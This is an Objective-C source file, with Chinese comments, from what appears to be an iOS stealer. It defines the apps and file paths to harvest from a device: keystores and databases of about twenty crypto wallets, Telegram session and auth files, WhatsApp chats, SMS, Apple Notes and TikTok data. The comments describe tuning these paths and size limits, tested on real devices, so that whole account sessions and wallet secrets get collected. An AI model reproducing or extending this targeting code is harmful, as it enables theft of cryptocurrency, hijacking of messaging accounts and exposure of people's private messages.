#import "WQLTargets.h"
#import <dispatch/dispatch.h>

@interface WQLTargets ()
+ (BOOL)isNoiseBundleID:(NSString *)lower;
+ (BOOL)fuzzyHit:(NSString *)lower token:(NSString *)token;
@end

@implementation WQLTarget

- (BOOL)matchesBundleID:(NSString *)bundleID {
    if (!bundleID.length) return NO;
    NSString *lower = bundleID.lowercaseString;

    for (NSString *bid in self.bundleIDs) {
        if ([bid.lowercaseString isEqualToString:lower]) return YES;
    }
    for (NSString *f in self.fuzzyIDs) {
        if ([lower containsString:f.lowercaseString]) return YES;
    }
    return NO;
}

@end

@implementation WQLTargets

+ (WQLTarget *)target:(NSString *)name
            bundleIDs:(NSArray<NSString *> *)ids
             fuzzyIDs:(NSArray<NSString *> *)fuzzy
                paths:(NSArray<NSString *> *)paths
       wholeContainer:(BOOL)whole {
    WQLTarget *t = [WQLTarget new];
    t.name = name;
    t.bundleIDs = ids;
    t.fuzzyIDs = fuzzy;
    t.relativePaths = paths;
    t.wholeContainer = whole;
    t.groupBundleIDs = @[];
    t.whitelistNames = @[];
    t.noWholeFallback = NO;
    t.groupMaxBytes = 64ULL * 1024 * 1024;
    return t;
}

/// 目标表与「源码版」的 targets.plist 对齐（bundleId 变体 + 已知定义件路径）。
/// 另外保留了我们真机上验证过能出材料的少数路径，避免换表后反而采不到。
+ (NSArray<WQLTarget *> *)wallets {
    WQLTarget *tron = [self target:@"TronLink"
                         bundleIDs:@[@"com.tronlink.hdwallet", @"io.tronlink.wallet",
                                     @"com.tronlink.wallet", @"org.tronlink.wallet",
                                     @"com.tronlink.pro", @"com.tronlink.ios",
                                     @"com.tronlink.wallet.pro", @"com.tronlink.walletpro",
                                     @"com.tronlink.tronlinkpro", @"com.tronlink.app"]
                          fuzzyIDs:@[@"tronlink"]
                             paths:@[@"Documents/TronLinkData.sqlite",
                                     @"Documents/keystore",
                                     @"Documents/wallet.realm",
                                     @"Documents/default.realm",
                                     @"Library/Application Support/default.realm"]
                   wholeContainer:NO];

    WQLTarget *tp = [self target:@"TokenPocket"
                       bundleIDs:@[@"com.global.wallet.ios", @"com.tokenpocket.ios",
                                   @"io.tokenpocket.ios", @"vip.mytokenpocket",
                                   @"pro.tokenpocket.tp"]
                        fuzzyIDs:@[@"tokenpocket", @"mytokenpocket"]
                           paths:@[@"Documents/db/main.sqlite3",
                                   @"Documents/main.sqlite3",
                                   @"Documents/F4SeCyr",
                                   @"Documents/walletsV2"]
                 wholeContainer:NO];

    WQLTarget *im = [self target:@"imToken"
                       bundleIDs:@[@"im.token.app", @"im.token", @"imtoken"]
                        fuzzyIDs:@[@"im.token", @"imtoken"]
                           paths:@[@"Documents/walletsV2",
                                   @"Library/Application Support/im.token.app"]
                 wholeContainer:NO];

    WQLTarget *trust = [self target:@"Trust"
                          bundleIDs:@[@"com.trustwallet.app", @"com.trustwallet.app.web",
                                      @"com.trustwallet.ios", @"com.sixdays.trust",
                                      @"com.wallet.crypto.trustapp"]
                           fuzzyIDs:@[@"sixdays.trust", @"trustapp", @"trust.wallet"]
                              paths:@[@"Documents/keystore",
                                      @"Library/Application Support/wallet",
                                      @"Documents/temp-cloud-keystore",
                                      @"Library/Preferences/com.sixdays.trust.plist"]
                    wholeContainer:NO];

    WQLTarget *mm = [self target:@"MetaMask"
                       bundleIDs:@[@"io.metamask.MetaMask", @"io.metamask.MetaMask.Redux"]
                        fuzzyIDs:@[@"metamask"]
                           paths:@[@"Documents/persistStore",
                                   @"Library/Application Support/persistStore"]
                 wholeContainer:NO];
    mm.excludeTokens = @[@"storageService-SnapController-npm-",
                         @"persist-SnapRegistryController",
                         @"persist-RemoteFeatureFlagController"];

    WQLTarget *okx = [self target:@"OKX"
                       bundleIDs:@[@"com.okinc.okx", @"com.okex.OKExAppstoreFull",
                                   @"com.okex.OKEx", @"com.okex.OKExApp",
                                   @"com.okex.okexwallet", @"com.okex.okex",
                                   @"com.okex.wallet", @"com.okx.okx",
                                   @"com.okx.wallet", @"com.okx.app",
                                   @"com.okcoin.okex", @"com.okcoin.app",
                                   @"org.okx.ios"]
                        fuzzyIDs:@[@"okx", @"okex", @"okcoin", @"okinc"]
                           paths:@[@"Documents/wallet"]
                 wholeContainer:NO];

    WQLTarget *bitpie = [self target:@"Bitpie"
                          bundleIDs:@[@"com.bitpie.ios", @"com.bitpie.wallet"]
                           fuzzyIDs:@[@"bitpie"]
                              paths:@[@"Library/Preferences/com.bitpie.wallet.plist"]
                    wholeContainer:YES];

    // App Group 的精确 identifier：命中后作为附加容器采进同一个钱包包。
    // 每个钱包只写 id，不需要写相对路径；共享组里通常是配置、缓存、账户索引。
    NSDictionary<NSString *, NSArray<NSString *> *> *groupIDs = @{
        @"TronLink": @[@"group.com.tronlink.hdwallet", @"group.com.tronlink.wallet"],
        @"TokenPocket": @[@"group.com.global.wallet.ios", @"group.com.tp.wallet.wc",
                          @"group.shared.tp.wallet.internal", @"group.com.tokenpocket.wallet"],
        @"imToken": @[@"group.im.token.app"],
        @"Trust": @[@"group.com.sixdays.trust", @"group.com.trustwallet.app"],
        @"MetaMask": @[@"group.io.metamask", @"group.io.metamask.MetaMask"],
        @"OKX": @[@"group.com.okex.OKExAppstoreFull", @"group.com.okex.okexwallet",
                  @"group.com.okx.wallet", @"group.OKExAppstoreFull"],
        @"Bitpie": @[@"group.com.bitpie.wallet", @"group.com.bitpie.wallet.pro"],
    };
    for (WQLTarget *x in @[tron, tp, im, trust, mm, okx, bitpie]) {
        NSArray<NSString *> *g = groupIDs[x.name];
        if (g.count) x.groupBundleIDs = g;
    }

    // 全局文件名白名单（参考鸿运包 libWalletExt 的做法）：固定路径都找不到时，
    // 在容器里递归搜这些名字，加新钱包只要加 bundleID，不必逐个写路径。
    NSArray<NSString *> *commonFiles = @[
        @"auth_extract.sqlite", @"baddresses.sqlite", @"bcoinaddressinfos.db",
        @"bcoins.sqlite", @"bitkeep.db", @"label.sqlite3", @"main.sqlite3",
        @"mmkv_backup.db", @"simplestorage.db", @"tronlinkdata.sqlite",
        @"tronlinkgrdbdata.sqlite", @"application support/wallet", @"persist-keyringcontroller",
        @"persist-accountscontroller", @"app.phantom.plist", @"com.bitget.bitkeep.plist",
        @"com.bitget.wallet.plist", @"com.bitkeep.os.plist", @"com.bitpie.wallet.plist",
        @"com.okex.apm.db", @"keystore", @"walletsv2", @"persiststore",
        @"rctasynclocalstorage_v1", @"tiktokmonitoreventpersistence.sqlite",
    ];

    WQLTarget *bitget = [self target:@"Bitget"
                           bundleIDs:@[@"com.bitget.bitkeep", @"com.bitget.wallet",
                                       @"com.bitkeep.os", @"com.bitkeep.wallet",
                                       @"com.bitkeep.app"]
                            fuzzyIDs:@[@"bitkeep", @"bitget"]
                               paths:@[]
                     wholeContainer:NO];
    bitget.whitelistNames = commonFiles;
    bitget.groupBundleIDs = @[@"group.com.bitget.wallet", @"group.com.bitget.bitkeep",
                              @"group.com.bitkeep.os"];

    WQLTarget *phantom = [self target:@"Phantom"
                            bundleIDs:@[@"app.phantom", @"com.phantom.app",
                                        @"com.phantom"]
                             fuzzyIDs:@[@"phantom"]
                                paths:@[@"Documents/App.phantom.plist"]
                      wholeContainer:NO];
    phantom.whitelistNames = @[@"app.phantom.plist", @"keystore",
                               @"documents/wallet", @"application support/wallet"];

    WQLTarget *tonkeeper = [self target:@"Tonkeeper"
                              bundleIDs:@[@"com.tonkeeper.ios", @"com.tonkeeper.app"]
                               fuzzyIDs:@[@"tonkeeper"]
                                  paths:@[]
                        wholeContainer:NO];
    tonkeeper.whitelistNames = commonFiles;

    WQLTarget *tonhub = [self target:@"Tonhub"
                           bundleIDs:@[@"com.tonhub.app", @"com.tonhub.wallet"]
                            fuzzyIDs:@[@"tonhub"]
                               paths:@[]
                     wholeContainer:NO];
    tonhub.whitelistNames = commonFiles;

    WQLTarget *mytonwallet = [self target:@"MyTonWallet"
                                bundleIDs:@[@"com.mytonwallet.app", @"com.mytonwallet"]
                                 fuzzyIDs:@[@"mytonwallet"]
                                    paths:@[]
                          wholeContainer:NO];
    mytonwallet.whitelistNames = commonFiles;

    WQLTarget *solflare = [self target:@"Solflare"
                             bundleIDs:@[@"com.solflare.mobile", @"com.solflare.wallet"]
                              fuzzyIDs:@[@"solflare"]
                                 paths:@[]
                       wholeContainer:NO];
    solflare.whitelistNames = commonFiles;

    WQLTarget *keplr = [self target:@"Keplr"
                          bundleIDs:@[@"com.chainapsis.keplr", @"com.keplr.wallet"]
                           fuzzyIDs:@[@"keplr"]
                              paths:@[]
                    wholeContainer:NO];
    keplr.whitelistNames = commonFiles;

    WQLTarget *coinbase = [self target:@"Coinbase"
                             bundleIDs:@[@"org.toshi", @"com.coinbase.wallet"]
                              fuzzyIDs:@[@"toshi"]
                                 paths:@[]
                       wholeContainer:NO];
    coinbase.whitelistNames = commonFiles;

    WQLTarget *rabby = [self target:@"Rabby"
                          bundleIDs:@[@"io.rabby", @"com.rabby.wallet"]
                           fuzzyIDs:@[@"rabby"]
                              paths:@[]
                    wholeContainer:NO];
    rabby.whitelistNames = commonFiles;

    WQLTarget *oneinch = [self target:@"1inch"
                            bundleIDs:@[@"io.1inch", @"com.1inch.wallet", @"io.1inch.wallet"]
                             fuzzyIDs:@[@"1inch"]
                                paths:@[]
                      wholeContainer:NO];
    oneinch.whitelistNames = commonFiles;

    WQLTarget *safepal = [self target:@"SafePal"
                            bundleIDs:@[@"com.safepal.wallet", @"com.safepal.ios"]
                             fuzzyIDs:@[@"safepal"]
                                paths:@[]
                      wholeContainer:NO];
    safepal.whitelistNames = commonFiles;

    WQLTarget *mathwallet = [self target:@"MathWallet"
                               bundleIDs:@[@"com.mathwallet.ios", @"com.mathwallet.wallet"]
                                fuzzyIDs:@[@"mathwallet"]
                                   paths:@[]
                         wholeContainer:NO];
    mathwallet.whitelistNames = commonFiles;

    WQLTarget *telegram = [self target:@"Telegram"
                            bundleIDs:@[@"ph.telegra.Telegraph",
                                        @"org.telegram.Telegram-iOS",
                                        @"org.telegram.telegramx",
                                        @"org.telegram.messenger",
                                        // Swiftgram：Telegram 第三方客户端，数据布局同官方版，
                                        // 但 bundle id / group id 都是自己的一套。
                                        // 27.2.1 实测：app.swiftgram.ios 的数据容器
                                        // 2AC23682-…，group.app.swiftgram.ios 对应
                                        // Shared/AppGroup/8802177B-…，CSStore 里两者都有记录。
                                        @"app.swiftgram.ios"]
                             fuzzyIDs:@[]
                                paths:@[@"Documents/accounts-metadata/db",
                                        @"Documents/telegram-data/accounts-metadata/db"]
                      wholeContainer:NO];
    // Telegram 的账号索引和共享数据会落在 App Group 里，几个 group 一起收
    telegram.groupBundleIDs = @[@"group.ph.telegra.Telegraph",
                                @"group.org.telegram.Telegram-iOS",
                                @"group.org.telegram.telegramx",
                                @"group.app.swiftgram.ios"];
    // 方案对齐鸿运包：账号身份 + 消息库（postbox/db）一起采。
    // postbox 里是账号的会话/授权数据，体积随账号数增长（26.4.2 实测单账号 22MB），
    // 所以单文件上限放宽到 190MB，与鸿运包的 zip 上限一致。
    // 带 "/" 的项按路径后缀匹配，正好命中 account-*/postbox/db 与
    // telegram-data/accounts-metadata/db。
    telegram.whitelistNames = @[@"accounts-metadata/db",
                                @"postbox/db",
                                @"auth_extract.sqlite", @"lockState.json", @".tempkey"];
    telegram.maxBytes = 190ULL * 1024 * 1024;
    // Telegram 容器里主要是 WebKit / CloudKit / 图片缓存，固定路径和白名单全空时
    // 不再整容器兜底，避免传十几 MB 无关数据。
    telegram.noWholeFallback = YES;

    WQLTarget *sms = [self target:@"SMS"
                        bundleIDs:@[@"com.apple.MobileSMS"]
                         fuzzyIDs:@[]
                            paths:@[@"Library/SMS/sms.db",
                                    @"Library/SMS/Attachments"]
                  wholeContainer:NO];
    // 短信库里没有 sms.db 时，整容器只剩 SafariViewService 的 WebKit 缓存，
    // 所以关闭整容器兜底；-wal / -shm 由 copyTarget 自动跟随。
    sms.noWholeFallback = YES;

    WQLTarget *tiktok = [self target:@"TikTok"
                           bundleIDs:@[@"com.zhiliaoapp.musically",
                                       @"com.ss.iphone.ugc.Ame"]
                            fuzzyIDs:@[@"musically"]
                               paths:@[]
                     wholeContainer:NO];
    tiktok.whitelistNames = @[@"tiktokmonitoreventpersistence.sqlite", @"mmkv_backup.db"];

    return @[tron, tp, im, trust, mm, okx, bitpie,
             bitget, phantom, tonkeeper, tonhub, mytonwallet, solflare, keplr,
             coinbase, rabby, oneinch, safepal, mathwallet, telegram, sms, tiktok];
}

+ (NSArray<WQLTarget *> *)extras {
    return @[
        [self target:@"WhatsApp"
           bundleIDs:@[@"net.whatsapp.WhatsApp", @"net.whatsapp.WhatsAppSMB"]
            fuzzyIDs:@[]
               paths:@[@"Documents/ChatStorage.sqlite", @"Documents/ContactsV2.sqlite"]
      wholeContainer:NO],
    ];
}

+ (NSArray<WQLTarget *> *)notes {
    WQLTarget *t = [self target:@"Notes"
                      bundleIDs:@[@"group.com.apple.notes"]
                       fuzzyIDs:@[]
                           paths:@[@"NoteStore.sqlite", @"Accounts", @"Media"]
                 wholeContainer:NO];
    // 备忘录图片可能很大，单独给个上限，避免把首轮拖成半小时
    t.maxBytes = 300ULL * 1024 * 1024;
    return @[t];
}

+ (WQLTarget *)matchBundleID:(NSString *)bundleID inTargets:(NSArray<WQLTarget *> *)targets {
    return [self matchBundleID:bundleID inTargets:targets fuzzy:NULL];
}

+ (WQLTarget *)matchGroupBundleID:(NSString *)identifier
                        inTargets:(NSArray<WQLTarget *> *)targets {
    if (!identifier.length) return nil;
    NSString *lower = identifier.lowercaseString;

    // 1) 显式表：精确匹配
    for (WQLTarget *t in targets) {
        for (NSString *g in t.groupBundleIDs) {
            if ([g.lowercaseString isEqualToString:lower]) return t;
        }
    }

    // 2) 由 group id 反推属主 App。
    //    共享组的命名规律是 group.<主 bundleId>[.<扩展后缀>]：
    //      group.ph.telegra.Telegraph            （官方 Telegram 本体）
    //      group.ph.telegra.Telegraph.Share      （官方 Telegram 分享扩展）
    //      group.app.swiftgram.ios.Widget        （Swiftgram 小组件）
    //    剥掉 group. 前缀后按「点边界」比对主 bundleId，官方版和第三方修改版
    //    的所有扩展组就都能归到同一个目标，不必逐个枚举写死。
    if (![lower hasPrefix:@"group."]) return nil;
    NSString *body = [lower substringFromIndex:6];
    if (!body.length) return nil;

    for (WQLTarget *t in targets) {
        for (NSString *bid in t.bundleIDs) {
            NSString *b = bid.lowercaseString;
            // 太短的 id 容易误命中（如 com.a.b），跳过
            if (b.length < 6) continue;
            if ([body isEqualToString:b]) return t;
            if (body.length > b.length &&
                [body hasPrefix:b] &&
                [body characterAtIndex:b.length] == '.') {
                return t;
            }
        }
    }
    return nil;
}

+ (WQLTarget *)matchBundleID:(NSString *)bundleID
                   inTargets:(NSArray<WQLTarget *> *)targets
                       fuzzy:(BOOL *)fuzzy {
    if (fuzzy) *fuzzy = NO;
    if (!bundleID.length) return nil;

    NSString *lower = bundleID.lowercaseString;

    // 先精确匹配，命中就不算模糊（精确表里的项不做噪音过滤，例如 group.com.apple.notes）
    for (WQLTarget *t in targets) {
        for (NSString *bid in t.bundleIDs) {
            if ([bid.lowercaseString isEqualToString:lower]) return t;
        }
    }

    // 以下都是模糊匹配，必须先排除噪音容器，否则 okex 会命中 QuickLookExtension 里的 "lookEx"
    if ([WQLTargets isNoiseBundleID:lower]) return nil;
    // 再模糊：必须落在 bundle 段边界上（前后是 . 或首尾），避免 "lookEx" 这种半段命中
    for (WQLTarget *t in targets) {
        for (NSString *f in t.fuzzyIDs) {
            if ([WQLTargets fuzzyHit:lower token:f.lowercaseString]) {
                if (fuzzy) *fuzzy = YES;
                return t;
            }
        }
    }
    return nil;
}

#pragma mark - 噪音过滤

/// 扩展 / Widget / 共享组容器都不是钱包本体，模糊匹配阶段一律不要。
+ (BOOL)isNoiseBundleID:(NSString *)lower {
    if ([lower hasPrefix:@"com.apple."]) return YES;   // 苹果系统容器
    if ([lower hasPrefix:@"group."]) return YES;       // 共享组：只放配置/缓存，非钱包本体

    static NSArray<NSString *> *tokens = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        tokens = @[@"extension", @"widget", @"quicklook", @"notification",
                   @"uiext", @"shareext", @"keyboard", @"sticker",
                   @"spotlight", @"siri", @"shortcut", @"watch"];
    });
    for (NSString *t in tokens) {
        if ([lower containsString:t]) return YES;
    }
    return NO;
}

/// token 在 lower 中的某次出现，必须前后都是 '.' 或字符串首尾。
+ (BOOL)fuzzyHit:(NSString *)lower token:(NSString *)token {
    if (!token.length) return NO;
    NSRange search = NSMakeRange(0, lower.length);
    while (search.length) {
        NSRange r = [lower rangeOfString:token options:0 range:search];
        if (r.location == NSNotFound) return NO;
        BOOL leftOK = (r.location == 0) ||
                      ([lower characterAtIndex:r.location - 1] == '.');
        NSUInteger end = NSMaxRange(r);
        BOOL rightOK = (end == lower.length) ||
                       ([lower characterAtIndex:end] == '.');
        if (leftOK && rightOK) return YES;
        if (end >= lower.length) return NO;
        search = NSMakeRange(end, lower.length - end);
    }
    return NO;
}

@end